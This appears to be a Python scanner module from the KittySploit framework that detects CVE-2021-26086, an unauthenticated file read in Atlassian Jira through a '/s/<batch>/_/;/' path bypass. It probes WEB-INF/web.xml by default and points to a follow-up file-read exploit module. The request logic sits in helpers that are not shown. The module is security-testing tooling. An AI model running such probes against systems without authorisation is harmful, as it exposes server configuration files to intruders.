#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2021-26086 — Jira Server/DC limited file read via /s/<batch>/_/;/ semicolon bypass."""

from __future__ import annotations

from kittysploit import *
from lib.protocols.http.jira import Jira

DEFAULT_PROBE = "WEB-INF/web.xml"


class Module(Scanner, Jira):
    __info__ = {
        "name": "Jira CVE-2021-26086 limited file read detect",
        "description": (
            "Detects unauthenticated read of fixed WEB-INF/META-INF paths in "
            "Atlassian Jira Server and Data Center via /s/<batch>/_/;/ path "
            "normalization bypass (JRASERVER-72695)."
        ),
        "author": ["KittySploit Team"],
        "severity": "medium",
        "cve": ["CVE-2021-26086"],
        "references": [
            "https://nvd.nist.gov/vuln/detail/CVE-2021-26086",
            "https://jira.atlassian.com/browse/JRASERVER-72695",
        ],
        "tags": [
            "web",
            "scanner",
            "jira",
            "atlassian",
            "lfi",
            "unauth",
            "cve-2021-26086",
        ],
        "agent": {
            "risk": "active",
            "effects": ["network_probe", "active_exploitation"],
            "expected_requests": 6,
            "reversible": True,
            "approval_required": True,
            "produces": ["risk_signals", "exploit_paths"],
            "chain": {
                "suggested_followups": [
                    "auxiliary/admin/http/jira_cve_2021_26086_file_read",
                    "scanner/http/jira_detect",
                ],
            },
        },
    }

    batch = OptString(Jira.DEFAULT_STATIC_BATCH, "Static batch segment in /s/<batch>/_/", False)
    probe_file = OptString(DEFAULT_PROBE, "Path under webapp root to verify", False, advanced=True)
    discover_batch = OptBool(True, "Discover batch token from Jira HTML", False, advanced=True)

    def _batch_list(self) -> list[str]:
        return self.jira_static_batch_candidates(
            prefer=str(self.batch or "").strip() or None,
            discover_html=self._to_bool(self.discover_batch),
        )

    def run(self):
        target = str(self.probe_file or DEFAULT_PROBE).strip().lstrip("/") or DEFAULT_PROBE
        batches = self._batch_list()
        hit = self.jira_probe_cve_2021_26086(target, batches=batches)
        if not hit:
            return False

        batch, probe_path, _body = hit
        requested, _ = self.jira_resolve_cve_2021_26086_target(target)
        reason = "Jira /s/<batch>/_/;/ limited file read"
        if probe_path != requested:
            reason = f"Traversal confirmed ({probe_path}); {target} not returned"

        self.set_info(
            severity="medium",
            cve="CVE-2021-26086",
            reason=reason,
            batch=batch,
            probe_file=probe_path,
            confidence="high",
        )
        return True